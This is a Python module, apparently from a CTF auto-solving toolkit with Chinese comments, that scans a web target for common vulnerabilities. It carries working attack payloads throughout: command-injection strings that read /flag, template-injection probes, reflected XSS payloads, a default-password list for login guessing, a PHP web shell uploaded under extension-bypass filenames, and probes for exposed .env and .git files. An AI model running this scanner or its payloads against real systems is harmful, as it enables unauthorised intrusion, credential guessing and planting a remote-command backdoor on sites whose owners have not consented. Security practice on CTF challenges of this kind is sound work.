"""Web 杂项探测：命令注入 / SSTI / 开放重定向 / XSS 反射 / 弱口令 / 上传绕过 / 备份与 Git 泄露。

每个探测都返回 (命中?, 证据)。全部无第三方依赖。
"""
from __future__ import annotations

import os
import re

from .util import Budget, Run, hit, say, step, trim, warn
from .web import Session, strip_param

CMDI = [
    ";id", "|id", "||id", "&&id", "$(id)", "`id`", ";cat /flag", "|cat /flag",
    "%0aid", "%0aid%0a", ";cat${IFS}/flag", "|cat${IFS}/flag",
]
SSTI = [
    ("{{7*7}}", "49"), ("${7*7}", "49"), ("#{7*7}", "49"),
    ("<%= 7*7 %>", "49"), ("{{7*'7'}}", "7777777"), ("{{config}}", "SECRET"),
    ("{%print(7*7)%}", "49"),
]
REDIR_KEYS = ["url", "redirect", "next", "return", "to", "r", "u", "target", "goto", "callback", "jump"]
WEAK_CREDS = [("admin", "admin"), ("admin", "123456"), ("admin", "password"),
              ("admin", "admin888"), ("root", "root"), ("test", "test"), ("admin", "admin123")]


class WebX:
    def __init__(self, url: str, budget: float = 200, out: Run | None = None, sess: Session | None = None):
        self.url = url
        self.bud = Budget(budget)
        self.run = out or Run("webx")
        self.s = sess or Session(timeout=8, follow=False)
        self.params: list[str] = []
        self.form = {"action": "", "method": "get", "fields": []}
        self.entry = url

    # ---------- 基础 ----------
    def load(self) -> str:
        r = self.s.get(self.url)
        page = r.text
        self.run.save("page.html", page)
        self.form = self.s.form(page)
        self.params = [p for p in self.form["fields"] if p.lower() not in ("submit", "button", "csrf", "token")]
        if not self.params:
            self.params = [p for p in re.findall(r"[?&]([A-Za-z_][A-Za-z0-9_]{0,20})=", self.url)]
        self.params = list(dict.fromkeys(self.params))[:5]
        act = self.form["action"]
        if act:
            if act.startswith("http"):
                self.entry = act
            elif act.startswith("/"):
                root = re.match(r"(https?://[^/]+)", self.url)
                self.entry = (root.group(1) if root else "") + act
            else:
                self.entry = self.url.rsplit("/", 1)[0] + "/" + act
        title = re.search(r"<title>([^<]*)", page, re.I)
        say(f"  {self.url}  action={self.entry}  method={self.form['method']}  "
            f"参数={self.params or '无'}  标题={title.group(1).strip() if title else '无'}")
        return page

    def send(self, param: str, payload: str) -> str:
        r = self.s.get(strip_param(self.entry, param), params={param: payload})
        self.run.harvest(r.text)
        return r.text

    # ---------- 命令注入 ----------
    def cmdi(self) -> bool:
        step("命令注入")
        for p in self.params:
            for pl in CMDI:
                if self.bud.over(2):
                    return False
                body = self.send(p, pl)
                if re.search(r"uid=\d+\([\w-]+\)\s+gid=\d+|root:x:0:0:|flag\{|CTF2?\{", body, re.I):
                    hit(f"命令注入命中: {p}={pl}")
                    self.run.save("cmdi_resp.txt", body)
                    return True
        say("  未见回显，必要时改盲注/外带（--blind 未实现）")
        return False

    # ---------- SSTI ----------
    def ssti(self) -> bool:
        step("SSTI")
        for p in self.params:
            for pl, expect in SSTI:
                if self.bud.over(2):
                    return False
                body = self.send(p, pl)
                if expect in body:
                    hit(f"SSTI 命中: {p}={pl} -> {expect}")
                    self.run.save("ssti_resp.txt", body)
                    return True
        return False

    # ---------- 开放重定向 ----------
    def redirect(self) -> bool:
        step("开放重定向")
        for p in self.params + REDIR_KEYS:
            for pl in ("https://example.com/", "//example.com/", "https:example.com"):
                if self.bud.over(1):
                    return False
                if p not in self.params:
                    # 用任意参数名试一次就够，避免无谓刷
                    pass
                r = self.s.get(self.entry, params={p: pl})
                loc = r.header("location")
                if loc and "example.com" in loc:
                    hit(f"开放重定向: {p}={pl} -> {loc}")
                    return True
        return False

    # ---------- XSS 反射 ----------
    def xss(self) -> bool:
        step("XSS 反射")
        marker = "ctfxss9q7"
        payloads = [f'"><svg/onload=alert("{marker}")>', f"<img src=x onerror=alert('{marker}')>",
                    f"javascript:alert('{marker}')"]
        for p in self.params:
            for pl in payloads:
                if self.bud.over(1):
                    return False
                body = self.send(p, pl)
                if marker in body and ("<svg" in body.lower() or "onerror" in body.lower()):
                    hit(f"XSS 反射点: {p}  载荷已原样回显")
                    self.run.save("xss_point.txt", f"{p} :: {pl}")
                    return True
        return False

    # ---------- 弱口令 ----------
    def weak_login(self) -> bool:
        if "password" not in " ".join(self.params).lower() and self.form["method"] != "post":
            return False
        step("弱口令")
        user_f = next((p for p in self.params if re.search(r"user|name|account|login", p, re.I)), self.params[0] if self.params else "username")
        pass_f = next((p for p in self.params if re.search(r"pass|pwd", p, re.I)), "password")
        for u, pw in WEAK_CREDS:
            if self.bud.over(1):
                return False
            r = self.s.post(self.entry, data={user_f: u, pass_f: pw})
            plain = re.sub(r"<[^>]+>", " ", r.text)
            if re.search(r"success|welcome|登录成功|dashboard|logout|退出", plain, re.I):
                hit(f"弱口令: {u}/{pw}")
                self.run.save("weak_login.txt", f"{u}:{pw}")
                return True
        return False

    # ---------- 上传 ----------
    def upload(self) -> bool:
        if "file" not in self.form["fields"]:
            return False
        step("上传后缀绕过")
        payload = "<?php echo 'CTFUPLOAD9Q7'; system($_GET['c'] ?? 'id'); ?>"
        for name in ("a.php", "a.php.jpg", "a.pHp", "a.php5", "a.phtml", "a.pht", "a.jpg"):
            if self.bud.over(2):
                return False
            boundary = "----ctfboundary9q7"
            body = (
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{name}\"\r\n"
                f"Content-Type: image/jpeg\r\n\r\n{payload}\r\n--{boundary}--\r\n"
            ).encode()
            r = self.s.request("POST", self.entry, data=body,
                               headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
            if "CTFUPLOAD9Q7" in r.text:
                hit(f"上传回显可执行痕迹: {name}")
                self.run.save("upload_name.txt", name)
                return True
        return False

    # ---------- 目录/文件泄露 ----------
    def leaks(self) -> bool:
        step("备份 / Git / robots")
        root = re.match(r"(https?://[^/]+)", self.url).group(1)
        cands = ["robots.txt", "www.zip", "backup.zip", "www.tar.gz", "index.php.bak",
                 ".git/HEAD", ".git/config", ".svn/entries", ".env", "flag.php", "flag.txt"]
        found = []
        home = self.s.get(root)
        bstat, blen = self.s.baseline(root)          # 软 404 基线：整站都返回 200 时靠长度分辨
        for c in cands:
            if self.bud.over(1):
                break
            r = self.s.get(f"{root}/{c}")
            if r.status == bstat and r.len == blen:
                continue                              # 和随机不存在路径一样长 -> 软 404
            if r.text == home.text or (r.len == home.len and r.status == home.status):
                continue                              # 重写规则把首页顶出来了：不是泄露
            if r.status == 200 and r.len > 0 and "not found" not in r.text.lower()[:200]:
                if c.endswith(("flag.php", "flag.txt")) or "ref:" in r.text or "DB_" in r.text or "APP_" in r.text:
                    hit(f"泄露: {root}/{c}")
                    self.run.save(f"leak_{c.replace('/', '_')}.txt", r.text)
                    self.run.harvest(r.text)
                    found.append(c)
        return bool(found)

    def run_all(self) -> list[str]:
        step(f"Web 综合探测 {self.url}")
        self.load()
        self.leaks()
        if not self.run.flags:
            self.cmdi()
        if not self.run.flags:
            self.ssti()
        if not self.run.flags:
            self.redirect()
        if not self.run.flags:
            self.xss()
        if not self.run.flags:
            self.upload()
        if not self.run.flags:
            self.weak_login()
        self.run.report()
        return list(self.run.flags)
